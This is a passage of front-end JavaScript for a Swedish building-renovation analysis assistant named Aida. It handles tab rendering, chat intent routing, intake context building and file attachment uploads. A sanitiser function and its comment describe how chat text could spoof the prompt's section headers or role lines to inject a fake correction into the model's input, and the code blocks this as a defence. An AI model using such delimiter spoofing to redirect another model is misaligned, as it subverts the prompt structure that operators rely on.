    const t = activeTab || defaultTab();
    if (t) switchTab(t);
    else document.getElementById('resultContent').innerHTML = STEPWISE_EMPTY;
  }
  updateConfirmBar();
  scheduleAutoSave();
}

// The chrome that only Stegvis owns: the six-step rail, the tab strip and the
// sticky gate. In the sheet they are not hidden decoration but claims that would
// be false - there is no current step, no current tab, and nothing to confirm.
function applyModeChrome() {
  MODES.forEach(m => {
    const b = document.getElementById('mode-' + m);
    if (b) b.classList.toggle('active', m === state.mode);
  });
  applyTabStripChrome();
  // The rail stays on screen in every mode because it carries the mode switch.
  // Only the steps go: a sheet has no step you are standing on. Same shape as
  // the tab strip's rule, one row up.
  const rail = document.querySelector('.progress-bar');
  if (rail) rail.classList.toggle('steps-hidden', isSheet());
}

// Ask the server for the outcome table and redraw. Called when the mode is
// entered, after every mutation while it is on, and after an analysis loads.
// Not on a timer and not on every render: every input to it changes only
// through a request, so anything more often would be asking the same question
// twice.
let _followupInFlight = false;
let _followupAgain = false;
async function refreshFollowup() {
  if (!state.project) return;
  // A request that arrives mid-flight is remembered, not dropped. Returning here
  // was wrong in the way that is hardest to see: the call succeeds, nothing
  // errors, and the table simply keeps the previous edit's numbers. Binding a
  // declaration and marking the row as reuse in the same second left the outcome
  // reading "Ingen EPD bunden" for a row that had one. Same lesson autoSave
  // already carries: the second caller has newer state, so it must not be the
  // one thrown away.
  if (_followupInFlight) { _followupAgain = true; return; }
  _followupInFlight = true;
  try {
    do {
      _followupAgain = false;
      const epoch = analysisEpoch;
      const r = await authFetch('/api/followup', {method: 'POST', headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({project: state.project, baseline: state.baseline,
                              selections: state.selections, as_built: state.as_built,
                              alternatives: state.alternatives, overrides: state.overrides})});
      const d = await r.json();
      // The table belongs to the analysis it was asked for. The one now on
      // screen asks again itself (restoreUI), which sets _followupAgain.
      if (epoch !== analysisEpoch) continue;
      if (d && !d.error) {
        state.followup = d;
        if (isFollowup()) renderSheet();
      }
    } while (_followupAgain);
  } catch (e) {
    // A failed outcome fetch leaves the previous table on screen rather than
    // blanking it. The numbers are stale, not wrong, and the sections around
    // them still work; a thrown error here used to take the whole redraw with it.
    console.warn('uppföljningen kunde inte hämtas', e);
  } finally {
    _followupInFlight = false;
    _followupAgain = false;
  }
}

function sectionExists(tab) {
  if (tab === 'projekt') return !!state.project;
  if (tab === 'baslinje') return !!state.baseline;
  if (tab === 'alternativ') return !!state.alternatives;
  if (tab === 'rapport') return !!state.reportMarkdown;
  return false;
}

// One place that re-renders whatever is currently on screen. Callers that used
// to test activeTab themselves now ask for this instead, so adding a mode does
// not mean finding every re-render site again.
function refreshResults() {
  if (isSheet()) { renderSheet(); return; }
  // A rerun can invalidate the very section being looked at: a full baseline
  // rerun nulls alternatives, the report, and every selection. Rendering nothing
  // would leave the old table sitting there with its radio buttons ticked,
  // describing choices that no longer exist. Fall back to the furthest section
  // that still does. (The old code called the renderer unguarded here, which
  // threw on the null and left the same stale table, minus the fallback.)
  if (!sectionExists(activeTab)) {
    const t = defaultTab();
    if (t) switchTab(t);
    else document.getElementById('resultContent').innerHTML = STEPWISE_EMPTY;
    return;
  }
  if (activeTab === 'projekt') renderProjektContent();
  else if (activeTab === 'baslinje') renderBaslinjeContent();
  else if (activeTab === 'alternativ') renderAlternativContent();
  else if (activeTab === 'rapport') renderRapportContent();
}

// === Tab system ===
function enableTab(name) {
  const tab = document.getElementById('tab-' + name);
  if (tab) tab.disabled = false;
  _anyTabEnabled = true;
  applyTabStripChrome();
}

function switchTab(name) {
  activeTab = name;
  // In the sheet every section is already on screen, so "switch to baslinje"
  // means "take me there". The pipeline calls this when a run finishes, which is
  // exactly when the user wants to be moved to the result.
  if (isSheet()) { renderSheet(); scrollToSection(name); return; }
  document.querySelectorAll('.results-tabs .tab').forEach(t => t.classList.remove('active'));
  const tab = document.getElementById('tab-' + name);
  if (tab) tab.classList.add('active');
  refreshResults();
}

function scrollToSection(key) {
  const el = document.getElementById('sheet-' + key);
  if (!el) return;
  // The move is worth animating: it shows the reader where they were taken. But
  // it is motion nobody asked for, so it obeys the system setting.
  const reduce = window.matchMedia && window.matchMedia('(prefers-reduced-motion: reduce)').matches;
  el.scrollIntoView({behavior: reduce ? 'auto' : 'smooth', block: 'start'});
}

// === Chat input ===
// Note: "kör" tas medvetet bort — det matchade "Kör omräkningen" och triggade
// oavsiktligt nästa steg. "kör vidare" fungerar fortfarande via "vidare".
const ADVANCE_RE = /\b(vidare|nästa|fortsätt|gå vidare|next|confirm|bekräfta)\b/i;
const ADVANCE_EXACT_RE = /^(ok|okej|ja)$/i;
// While a component waits on an answer, only a message that is nothing but the
// command goes on. ADVANCE_RE matches anywhere, and "vet inte, kör vidare med
// det troligaste" or "det blir innebandy nästa år" are answers.
const ADVANCE_ONLY_RE = /^\s*(ok(ej)?[,.!]?\s+)?(gå vidare|kör vidare|fortsätt|vidare|nästa( steg)?|next|confirm|bekräfta)[.!\s]*$/i;
const CORRECTION_RE = /\b(ändra|nej|fel|byt|korrigera|gör om|uppdatera|ta bort|lägg till|ändring|rätta|fixa|nytt? antal|inte \d|ska vara|stämmer inte|borde vara)\b/i;
// Adding a component once alternatives exist. Matilda's "lägg till krokar i
// fikarummet" (2026-10-12) was caught as a correction and reran the whole
// alternatives search with the sentence as feedback; nothing was added. The
// chat agent's add_component adds it and asks for its baseline and
// alternatives only, so the other choices stay.
const ADD_RE = /\b(lägg|lägga|lägger) till\b/i;
// The user steers hard towards replacing ("armaturerna måste bytas", "retrofit är
// inte aktuellt"). Once there is a baseline it goes to the chat agent, which does as she
// says and asks once why (DECISIONS 33): the router could take a statement for a
// question, and a correction would rerun everything without the question. Only
// routing, so it may be wider than hard_choice.py, which decides.
const HARD_REPLACE_RE = /måste\s+(?:\S+\s+){0,3}?(?:byt|ersätt|riv|bort\b|ut\b)|\b(?:alla?|allt|samtliga)\b[^.!?]{0,60}\bska\s+(?:\S+\s+){0,2}?(?:byt|ersätt|riv|bort\b)|\b(?:retrofit|renover|lagning|reparation)\S*[^.!?]{0,40}\b(?:inte|ej)\s+(?:\S+\s+)?aktuell|\b(?:inte|ej)\s+aktuellt\s+(?:med|att)\s/i;

// A named replacement ("ska bytas till treglas") and "måste inte bytas" are
// corrections, and keep the paths they had. "Till sommaren" and "till nytt" name
// no material.
const NAMED_REPLACEMENT_RE = /(?:byt|ersätt)\S*\s+(?:ut\s+)?(?:till|mot|med)\s+(?!ny|i\s|sommar|höst|vinter|vår|nästa)/i;
function steersHardWords(text) {
  const said = text.replace(/måste inte\b.*?(?=\butan\b|[.,!?]|$)/gi, '');
  return HARD_REPLACE_RE.test(said) && !NAMED_REPLACEMENT_RE.test(said);
}

// Build the context string we feed back into intake when the user makes a
// correction. Includes everything intake might otherwise re-ask about:
// projektnamn, byggnadstyp, area, komponenter, plus a tail of chat history so
// previously-answered clarifications (byggnadsår, krav, omfattning) are not
// re-asked. Reason: intake.py runs stateless on a single string description,
// so anything the model needs must travel in that string.
// Strip delimiter strings from message content so user or model text cannot
// impersonate the structural headers in the prompt below. Without this, a chat
// turn containing "Korrigering från användaren:" would inject a fake
// correction section into the next intake call.
function _scrubCtxDelimiters(s) {
  if (typeof s !== 'string') return '';
  return s
    .replace(/Korrigering från användaren:/gi, '[korrigering]')
    .replace(/Tidigare diskussion i sessionen:/gi, '[diskussion]')
    .replace(/Svar på Aidas frågor:/gi, '[svar]')
    .replace(/Aidas frågor:/gi, '[frågor]')
    .replace(/Komponenter som redan identifierats:/gi, '[komponenter]')
    .replace(/Projektbeskrivning:/gi, '[beskrivning]')
    .replace(/^(Användaren?|Aida):/gim, '$1​:');  // zero-width space prevents role-line spoofing
}

// === Intake memory ===
// What the user has told the intake so far: the description first, then every
// answer with the question it answered ({q?, a}). Each intake call is built from
// the whole log, and the log is kept on the project (intake_log), so an answer
// from two rounds back is still there in the third. Before this a round sent the
// latest answer and the component names only: Matilda was asked again how many
// use the fikarum after saying 12 (2026-10-07), and Patrik's gruppboende was
// asked twice for its target group (2026-10-12).
function intakeLogOf(project) {
  if (project && Array.isArray(project.intake_log) && project.intake_log.length) {
    return project.intake_log.slice();
  }
  // Analyses from before the log: what the model wrote down of the user's own
  // words is the closest thing there is.
  const na = (project && project.needs_analysis) || {};
  const first = String(na.from_user || (project && project.description) || '').trim();
  return first ? [{a: first}] : [];
}

// `raw` for the description saved on the project: the user's words as written.
// Scrubbed for the model, so a pasted "Svar på Aidas frågor:" cannot pose as
// one of the sections.
function renderIntakeLog(log, raw) {
  const clean = raw ? (t => String(t)) : (t => _scrubCtxDelimiters(String(t)));
  const [first, ...rest] = log || [];
  let out = clean((first && first.a) || '');
  if (rest.length) {
    out += '\n\nSvar på Aidas frågor:\n' + rest.map(e =>
      (e.q ? 'Aida: ' + clean(e.q) + '\n' : '') +
      'Användaren: ' + clean(e.a || '')).join('\n');
  }
  return out;
}

// The components an earlier round already found, carried into the next one.
// Without them every round started over from the text and could drop what it
// had found: Patrik's "Innerväggar – uppdelning i tre verkstäder" was listed
// after the first round and gone after the second (2026-09-29), so the baseline
// had the doors but not the walls they sit in.
function foundOf(components) {
  return (components || []).filter(c => c && c.name)
    .map(c => ({name: c.name, quantity: c.quantity, unit: c.unit}));
}
function renderFound(found) {
  const items = (found || []).filter(c => c && c.name).map(c =>
    _scrubCtxDelimiters(String(c.name)) + (c.quantity != null && c.unit ? ' (' + c.quantity + ' ' + c.unit + ')' : ''));
  return items.length ? '\n\nKomponenter som redan identifierats: ' + items.join('; ') + '.' : '';
}

// The questions Aida is waiting on an answer to, for the router: the intake
// turns are not in the model's history, so without them it cannot tell that
// "Det finns problem med ljudöverföring" answers one of them.
function pendingQuestions() {
  if (state.pendingIntake && state.pendingIntake.question) return [state.pendingIntake.question];
  if (state.step === 'intake_done') return shownQuestions(state.project);
  return openAlternativeQuestions().map(q => q.name + ': ' + q.question);
}

// What the alternatives step asked instead of suggesting something, one per
// component (Henric 2026-10-12: "alternativsteget kan också få ställa frågor
// vid behov"). The component has no alternatives until the answer comes; the
// chat agent takes the answer, writes it on the component (its usage context)
// and reruns just that component.
function alternativeQuestions(alternatives) {
  const comps = (alternatives && Array.isArray(alternatives.components)) ? alternatives.components : [];
  return comps.map(c => ({cid: c && c.component_id, name: String((c && c.component_name) || ''),
                          question: String((c && c.question) || '').replace(/\s+/g, ' ').trim()}))
    .filter(q => q.cid && q.question);
}
// Only while the alternatives are what is on the table: after a baseline rerun
// the step is baseline_done and the old question belongs to nothing.
function openAlternativeQuestions() {
  return (state.step === 'alternatives_done' || state.step === 'report_done')
    ? alternativeQuestions(state.alternatives) : [];
}
// Components that already have alternatives on screen. A rerun of those must
// come back with alternatives: a question there would take the list, and the
// choice made from it, away ("tänk bredare" answered with a question).
function settledComponentIds() {
  const comps = (state.alternatives && Array.isArray(state.alternatives.components)) ? state.alternatives.components : [];
  return comps.filter(c => c && Array.isArray(c.alternatives) && c.alternatives.length > 0).map(c => c.component_id);
}
function alternativeQuestionsMsg(qs) {
  if (!qs.length) return '';
  const lead = qs.length === 1
    ? 'Innan jag föreslår något för en av komponenterna behöver jag veta en sak:'
    : 'Innan jag föreslår något för de här komponenterna behöver jag veta lite mer:';
  return lead + '\n' + qs.map(q => '- **' + q.name.replace(/\*/g, '') + ':** ' + q.question).join('\n')
    + '\n\nSvara här i chatten, så tar jag fram förslagen. Vet du inte, säg det, så utgår jag från det troligaste.';
}
function alternativeQuestionRowHtml(comp) {
  const q = String((comp && comp.question) || '').replace(/\s+/g, ' ').trim();
  if (!q) return '';
  return '<tr class="alt-question"><td></td><td><span class="type-badge type-question">Fråga</span></td>'
    + '<td colspan="6"><div class="alt-question-text">' + esc(q) + '</div>'
    + '<div class="alt-question-hint">Svara i chatten, så kommer förslagen. Till dess räknas komponenten som konventionell.</div></td></tr>';
}

// The intake log so far: a correction that asked something back holds its own
// log (with the correction in it) until the answer comes.
function currentIntakeLog() {
  return state.pendingIntake ? state.pendingIntake.log.slice() : intakeLogOf(state.project);
}

// A correction to a project that already exists, through intake. `questions`
// are the ones the confirm message asked, which the text may be answering.
function correctionIntake(text, questions) {
  const qs = questions || [];
  const log = currentIntakeLog().concat([qs.length ? {q: qs.join(' '), a: text} : {a: text}]);
  return runIntake(buildCorrectionContext(text, qs),
                   {log, found: foundOf(state.project && state.project.components)});
}

// The hard choices Aida has asked about, as she asked them. A correction builds
// the components anew, and the server reads this back so that she asks once
// (QUESTION in hard_choice.py is the same sentence).
function askedHardChoices(project) {
  const names = ((project && project.components) || [])
    .filter(c => c && (c.hard_choice === 'frågat' || c.hard_choice === 'ändrat')).map(c => c.name);
  return names.length ? 'Du har sagt att det här ska bytas: ' + names.join(', ') + '. Varför måste det bytas?' : '';
}

function buildCorrectionContext(text, questions) {
  // Guard: without core project fields we cannot build a useful ctx; pass the
  // raw correction text so intake at least sees the user's intent without
  // "undefined, undefined m2" garbage.
  if (!state.project || !state.project.building_type || state.project.area_bta == null) {
    return text;
  }
  let ctx = '';
  if (state.project.name) ctx += 'Projektnamn: ' + state.project.name + '.\n\n';
  const log = currentIntakeLog();
  if (log.length) ctx += 'Projektbeskrivning:\n' + renderIntakeLog(log) + '\n\n';
  ctx += state.project.building_type + ', ' + state.project.area_bta + ' m2.' +
         renderFound(foundOf(state.project.components));
  const hist = llmHistory();
  if (hist.length > 0) {
    const tail = hist.slice(-8).map(m => {
      const role = (m.role === 'user') ? 'Användare' : 'Aida';
      return role + ': ' + _scrubCtxDelimiters(m.content || '');
    }).join('\n');
    ctx += '\n\nTidigare diskussion i sessionen:\n' + tail;
  }
  const askedBefore = askedHardChoices(state.project);
  if (askedBefore) ctx += '\n\nAidas frågor: ' + _scrubCtxDelimiters(askedBefore);
  if (questions && questions.length) {
    ctx += '\n\nAidas frågor: ' + questions.map(q => _scrubCtxDelimiters(String(q))).join(' ');
  }
  ctx += '\n\nKorrigering från användaren: ' + _scrubCtxDelimiters(text);
  return ctx;
}

// === Attachments (orchestration-redesign §14) ===
// The browser uploads straight to Supabase Storage, because Vercel caps a
// request at 4.5 MB; the server only ever sees a path. Every file on the
// analysis rides along with every turn until the user removes it, which is
// what "Aida remembers the file" means.
const ATTACH_BUCKET = 'aida-attachments';
const ATTACH_MAX_FILES = 10;
const ATTACH_MAX_BYTES = 20 * 1024 * 1024;
const ATTACH_TYPES = {
  pdf: 'application/pdf', png: 'image/png', jpg: 'image/jpeg', jpeg: 'image/jpeg',
  webp: 'image/webp', gif: 'image/gif',
  docx: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
  xlsx: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
  csv: 'text/csv', txt: 'text/plain',
};
const ATTACH_OLD = {xls: '.xlsx', doc: '.docx'};
// The model scales images past this edge down anyway, so doing it here loses
// nothing it would have seen, and keeps a phone photo under the API's 5 MB.
const ATTACH_IMAGE_EDGE = 1568;
const ATT_ICON_DOC = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/></svg>';
const ATT_ICON_IMG = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="3" y="3" width="18" height="18" rx="2"/><circle cx="8.5" cy="8.5" r="1.5"/><polyline points="21 15 16 10 5 21"/></svg>';

let _pendingAttachmentIds = [];  // added since the last message went out
let _uploadsInFlight = [];       // awaited before a message goes out
const _uploading = new Map();    // key -> file name, shown as "Laddar upp…"
let _failedUploads = [];         // {key, name, error}, shown until dismissed
let _ensuringRow = null;

function attachmentRefs() {
  return (state.attachments || []).map(a => ({path: a.path, name: a.name}));
}

function _attExt(name) {
  const i = String(name).lastIndexOf('.');
  return i === -1 ? '' : String(name).slice(i + 1).toLowerCase();
}

// The storage key: ASCII, starts with a letter or digit, keeps its extension.
// Must satisfy _PATH_RE in attachments.py; test_attachments_ui.js checks the two
// against each other. The name the user sees is kept separately and untouched.
function _attSafeName(name) {
  const ext = _attExt(name).replace(/[^a-z0-9]/g, '').slice(0, 10);
  const raw = String(name);
  const dot = raw.lastIndexOf('.');
  let stem = (dot === -1 ? raw : raw.slice(0, dot)).normalize('NFD').replace(/[\u0300-\u036f]/g, '')
    .replace(/[^A-Za-z0-9._-]+/g, '_').replace(/\.{2,}/g, '.').replace(/^[^A-Za-z0-9]+/, '').slice(0, 100).replace(/[._-]+$/, '');
  // The server refuses any path containing '..', so runs of dots collapse.
  // A name in another script has no letters left after this; the extension
  // still decides how the server reads the file, so it must survive.
  if (!stem) stem = 'fil';
  return ext ? stem + '.' + ext : stem;
}

function _attSize(n) {
  if (n < 1024 * 1024) return Math.max(1, Math.round(n / 1024)) + ' kB';
  return (n / 1024 / 1024).toFixed(1).replace('.', ',') + ' MB';
}

// null when the file may be uploaded, otherwise the sentence that says why not.
function attachmentCheck(file) {
  const ext = _attExt(file.name);
  if (ATTACH_OLD[ext]) return 'Filtypen .' + ext + ' stöds inte. Spara som ' + ATTACH_OLD[ext] + ' och bifoga igen.';
  if (!ATTACH_TYPES[ext]) return 'Filtypen ' + (ext ? '.' + ext : '(ingen)') + ' stöds inte. Bifoga PDF, bild, Word (.docx), Excel (.xlsx), CSV eller text.';
  if (file.size === 0) return 'Filen är tom.';
  if (file.size > ATTACH_MAX_BYTES) return 'Filen är ' + _attSize(file.size) + '. Största storlek är 20 MB.';
  return null;
}

async function _scaleImage(file) {
  const ext = _attExt(file.name);
  // GIF may be animated and is rarely a photo; leave it alone.
  if (['png', 'jpg', 'jpeg', 'webp'].indexOf(ext) === -1 || typeof createImageBitmap !== 'function') return file;
  let bmp;
  try { bmp = await createImageBitmap(file); } catch (e) { return file; }
  const edge = Math.max(bmp.width, bmp.height);
  if (edge <= ATTACH_IMAGE_EDGE && file.size <= 4 * 1024 * 1024) { if (bmp.close) bmp.close(); return file; }
  const k = Math.min(1, ATTACH_IMAGE_EDGE / edge);
  const canvas = document.createElement('canvas');
  canvas.width = Math.round(bmp.width * k);
  canvas.height = Math.round(bmp.height * k);
  canvas.getContext('2d').drawImage(bmp, 0, 0, canvas.width, canvas.height);
  if (bmp.close) bmp.close();
  // PNG stays PNG: a drawing with transparency would turn black as JPEG.
  const png = ext === 'png';
  const blob = await new Promise(r => canvas.toBlob(r, png ? 'image/png' : 'image/jpeg', 0.88));
  if (!blob) return file;
  return new File([blob], png ? file.name : file.name.replace(/\.[^.]+$/, '') + '.jpg', {type: blob.type});
}

// The path carries the analysis id, so the row has to exist before the first
// upload. Shared, so three files dropped at once create one row and not three.
async function _ensureAnalysisRow() {
  if (currentAnalysisId) return currentAnalysisId;
  if (!_ensuringRow) {
    _ensuringRow = (async () => {
      for (let i = 0; i < 4 && !currentAnalysisId; i++) {
        await autoSave();
        if (!currentAnalysisId) await new Promise(r => setTimeout(r, 600));
      }
      return currentAnalysisId;
    })().finally(() => { _ensuringRow = null; });
  }
  return _ensuringRow;
}

function uploadAttachments(fileList) {
  const files = Array.from(fileList || []);
  if (!files.length) return;
  if (!HAS_SUPABASE || !supabaseClient || !currentUser) {
    addMsg('Logga in för att bifoga filer.', 'system');
    return;
  }
  files.forEach(file => {
    const p = _uploadOne(file);
    _uploadsInFlight.push(p);
    p.finally(() => { _uploadsInFlight = _uploadsInFlight.filter(x => x !== p); });
  });
}

async function _uploadOne(original) {
  const key = 'u' + Math.random().toString(36).slice(2);
  const fail = (error) => {
    _uploading.delete(key);
    _failedUploads.push({key, name: original.name, error});
    renderAttachmentTray();
  };
  const problem = attachmentCheck(original);
  if (problem) return fail(problem);
  if ((state.attachments || []).length + _uploading.size >= ATTACH_MAX_FILES) {
    return fail('Högst ' + ATTACH_MAX_FILES + ' filer per analys. Ta bort någon först.');
  }
  _uploading.set(key, original.name);
  renderAttachmentTray();
  const bucket = supabaseClient.storage.from(ATTACH_BUCKET);
  try {
    const aid = await _ensureAnalysisRow();
    if (!aid) return fail('Analysen gick inte att spara, så filen har ingenstans att ligga. Försök igen.');
    const file = await _scaleImage(original);
    const ext = _attExt(file.name);
    const id = crypto.randomUUID();
    const path = currentUser.id + '/' + aid + '/' + id + '-' + _attSafeName(file.name);
    const up = await bucket.upload(path, file, {contentType: ATTACH_TYPES[ext], upsert: false});
    if (up.error) return fail('Uppladdningen misslyckades: ' + (up.error.message || 'okänt fel') + '.');
    // Read it once now, so a broken or oversized file is refused while the user
    // is still looking at it and not three messages later.
    const r = await authFetch('/api/attachments/check', {method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({attachment: {path, name: file.name}})});
    const d = await r.json();
    if (d.error) {
      await bucket.remove([path]);
      const prefix = file.name + ': ';
      return fail(d.error.indexOf(prefix) === 0 ? d.error.slice(prefix.length) : d.error);
    }
    // Switched project while this was uploading: it belongs to the analysis the
    // user left, which is not loaded, so it goes rather than lingers unseen.
    if (currentAnalysisId !== aid) { await bucket.remove([path]); _uploading.delete(key); renderAttachmentTray(); return; }
    state.attachments = (state.attachments || []).concat([{
      id, name: file.name, mime: ATTACH_TYPES[ext], size: file.size, path,
      added_at: new Date().toISOString(), pages: d.pages || null,
    }]);
    _pendingAttachmentIds.push(id);
    _uploading.delete(key);
    renderAttachmentTray();
    if (d.note) {
      const kept = d.note.replace(/^\[Avkortat:\s*/, '').replace(/\]$/, '');
      addMsg('Aida läser bara början av ' + esc(file.name) + ' eftersom den är lång: ' + esc(kept), 'system');
    }
    scheduleAutoSave();
  } catch (e) {
    console.error('Attachment upload failed:', e);
    fail('Uppladdningen misslyckades. Kontrollera nätverket och försök igen.');
  }
}

async function removeAttachment(id) {
  const a = (state.attachments || []).find(x => x.id === id);
  if (!a) return;
  state.attachments = state.attachments.filter(x => x.id !== id);
  _pendingAttachmentIds = _pendingAttachmentIds.filter(x => x !== id);
  renderAttachmentTray();
  document.querySelectorAll('.msg-atts .att-chip[data-att-id="' + id + '"]').forEach(_markChipRemoved);
  scheduleAutoSave();
  try {
    const res = await supabaseClient.storage.from(ATTACH_BUCKET).remove([a.path]);
    if (res && res.error) console.error('Attachment delete failed:', res.error);
  } catch (e) { console.error('Attachment delete failed:', e); }
}

// On a project switch. An upload still running belongs to the analysis being
// left: its chip must not sit in the new tray, and the new project's first
// message must not wait for it. _uploadOne notices the switch and deletes the
// file itself when it lands.
function _resetAttachmentSession() {
  _pendingAttachmentIds = [];
  _failedUploads = [];
  _uploading.clear();
  _uploadsInFlight = [];
}

function dismissFailedUpload(key) {
  _failedUploads = _failedUploads.filter(f => f.key !== key);
  renderAttachmentTray();
}

function _attChip(opts) {
  const chip = document.createElement('span');
  chip.className = 'att-chip' + (opts.cls ? ' ' + opts.cls : '');
  if (opts.id) chip.dataset.attId = opts.id;
  chip.innerHTML = /^image\//.test(opts.mime || '') ? ATT_ICON_IMG : ATT_ICON_DOC;
  const name = document.createElement('span');
  name.className = 'att-name';
  name.textContent = opts.name;
  name.title = opts.name;
  chip.appendChild(name);
  if (opts.meta) {
    const meta = document.createElement('span');
    meta.className = 'att-meta';
    meta.textContent = opts.meta;
    chip.appendChild(meta);
  }
  if (opts.onRemove) {
    const btn = document.createElement('button');
    btn.type = 'button';
    btn.textContent = '×';
    btn.setAttribute('aria-label', opts.removeLabel);
    btn.title = opts.removeLabel;
    btn.onclick = opts.onRemove;
    chip.appendChild(btn);
  }
  return chip;
}

function _attMeta(a) {
  let meta = _attSize(a.size || 0);
  if (a.pages) meta += ', ' + a.pages + (a.pages === 1 ? ' sida' : ' sidor');
  return meta;
}

function renderAttachmentTray() {
  const tray = document.getElementById('attTray');
  if (!tray) return;
  tray.innerHTML = '';
  (state.attachments || []).forEach(a => tray.appendChild(_attChip({
    name: a.name, mime: a.mime, meta: _attMeta(a),
    removeLabel: 'Ta bort ' + a.name, onRemove: () => removeAttachment(a.id)})));
  _uploading.forEach(name => tray.appendChild(_attChip({name, meta: 'Laddar upp…', cls: 'uploading'})));
  _failedUploads.forEach(f => tray.appendChild(_attChip({
    name: f.name, meta: f.error, cls: 'failed',
    removeLabel: 'Stäng', onRemove: () => dismissFailedUpload(f.key)})));
}

function _markChipRemoved(chip) {
  chip.classList.add('removed');
  let meta = chip.querySelector('.att-meta');
  if (!meta) { meta = document.createElement('span'); meta.className = 'att-meta'; chip.appendChild(meta); }
  meta.textContent = 'borttagen';
}

// The files a message carried, drawn in its bubble. A file removed since then
// stays listed, struck through: the transcript records what was sent.
function msgAttachmentsEl(list) {
  const wrap = document.createElement('div');
  wrap.className = 'msg-atts';
  const live = new Set((state.attachments || []).map(a => a.id));
  list.forEach(a => {
    const chip = _attChip({id: a.id, name: a.name, mime: a.mime});
    if (!live.has(a.id)) _markChipRemoved(chip);
    wrap.appendChild(chip);
  });
  return wrap;
}

function setupAttachmentInputs() {
  if (!HAS_SUPABASE) return;
  const panel = document.querySelector('.chat-container');
  const input = document.getElementById('userInput');
  if (!panel || !input) return;
  const hasFiles = e => !!(e.dataTransfer && Array.from(e.dataTransfer.types || []).indexOf('Files') !== -1);
  let depth = 0;
  panel.addEventListener('dragenter', e => { if (!hasFiles(e)) return; e.preventDefault(); depth++; panel.classList.add('dropping'); });
  panel.addEventListener('dragover', e => { if (!hasFiles(e)) return; e.preventDefault(); e.dataTransfer.dropEffect = 'copy'; });
  panel.addEventListener('dragleave', e => { if (!hasFiles(e)) return; depth = Math.max(0, depth - 1); if (!depth) panel.classList.remove('dropping'); });
  panel.addEventListener('drop', e => {
    if (!hasFiles(e)) return;
    e.preventDefault(); depth = 0; panel.classList.remove('dropping');
    uploadAttachments(e.dataTransfer.files);
  });
  // A file dropped beside the panel would otherwise replace the whole app with it.
  window.addEventListener('dragover', e => { if (hasFiles(e)) e.preventDefault(); });
  window.addEventListener('drop', e => { if (hasFiles(e)) e.preventDefault(); });
  input.addEventListener('paste', e => {
    const files = e.clipboardData && e.clipboardData.files;
    if (files && files.length) { e.preventDefault(); uploadAttachments(files); }
  });
}
if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', setupAttachmentInputs);
else setupAttachmentInputs();

// Enter sends, Shift+Enter starts a new line. Not while an input method is
// composing a character, where Enter confirms the character.
function chatKeydown(e) {
  if (e.key !== 'Enter' || e.shiftKey || e.isComposing) return;
  e.preventDefault();
  sendMessage();
}

function autoGrow(el) {
  if (!el || !el.style) return;
  el.style.height = 'auto';
  // scrollHeight leaves out the border, and box-sizing is border-box: without
  // it the box is two pixels short and shows a scrollbar on the first line.
  const border = (el.offsetHeight || 0) - (el.clientHeight || 0);
  el.style.height = Math.min(el.scrollHeight + Math.max(border, 0), 160) + 'px';
}

// The message reached the server and took effect. From here a failure belongs
// to something it set off (a rerun after an added component), and putting the
// text back would send the same edit twice.
function messageTaken() { _lastSentText = null; }

// A message whose call failed goes back in the field, so it can be sent again
// without retyping (testgruppen 2026-10-12: a long description was lost to a
// timeout). Not into another analysis, and never over something already typed.
function restoreUnsent(text, failuresBefore, epoch) {
  if (!text || _sendFailures <= failuresBefore || epoch !== analysisEpoch) return false;
  const input = document.getElementById('userInput');
  if (!input || input.value.trim()) return false;
  input.value = text;
  autoGrow(input);
  return true;
}

async function sendMessage() {
  const epoch = analysisEpoch;
  const before = _sendFailures;
  _lastSentText = null;
  try {
    await _sendMessage();
  } catch (e) {
    _sendFailures++;
    throw e;
  } finally {
    restoreUnsent(_lastSentText, before, epoch);
  }
}

async function _sendMessage() {
  const input = document.getElementById('userInput');
  if (!input.value.trim() && !_pendingAttachmentIds.length && !_uploadsInFlight.length) return;
  // Read before the first await. Every step below must run against the
  // analysis the message was typed in, or not at all (save review F2-F4).
  const epoch = analysisEpoch;
  // Same gesture window as confirmStep: a chat message can kick off a rerun
  // that takes just as long as a first run. Before any await, or the browser
  // no longer counts it as the click that asked.
  maybeAskForNotifications();
  // A file still uploading belongs to this message, not the next one.
  if (_uploadsInFlight.length) {
    setLoading(true);
    await Promise.allSettled(_uploadsInFlight);
    // Switched while the files uploaded: the text stays in the box, and the
    // indicator belongs to the analysis now on screen.
    if (epoch !== analysisEpoch) return;
    setLoading(false);
  }
  let text = input.value.trim();
  const sentFiles = (state.attachments || []).filter(a => _pendingAttachmentIds.indexOf(a.id) !== -1)
    .map(a => ({id: a.id, name: a.name, mime: a.mime}));
  if (!text && !sentFiles.length) return;
  _lastSentText = text;
  if (!text) text = 'Bifogat: ' + sentFiles.map(a => a.name).join(', ');
  _pendingAttachmentIds = [];
  input.value = '';
  autoGrow(input);
  // Keep the entry: whether this message becomes a turn the model remembers
  // depends on which branch below handles it (advisory and chat do, intake and
  // "kör vidare" do not — same split the in-memory chatHistory had).
  const userEntry = addMsg(text, 'user', undefined, sentFiles);
  setLoading(true);

  // A component the alternatives step asked about: a message without a
  // question mark is the answer, and goes to the chat agent, which knows which
  // component it belongs to. Read before the advance check, because "ja" to
  // "Ska golvet tåla bollsport?" is an answer and not "generera rapporten",
  // and before the correction check, because "nej, det är ett klassrum" would
  // otherwise rerun every component with that sentence as a global wish.
  const answersAlternatives = openAlternativeQuestions().length > 0 && text.indexOf('?') === -1;
  // Detect "advance to next step" intent at confirmation gates
  const wantsAdvance = answersAlternatives
    ? ADVANCE_ONLY_RE.test(text)
    : (ADVANCE_RE.test(text) || ADVANCE_EXACT_RE.test(text.trim()));
  const wantsCorrection = CORRECTION_RE.test(text);
  // After the alternatives, "lägg till X" / "kan du lägga till X?" adds a
  // component through the chat agent, which also answers it if it was a
  // question. Not routed: the router would answer "lägga till" as a question,
  // and an answer changes nothing. Earlier steps keep their own paths.
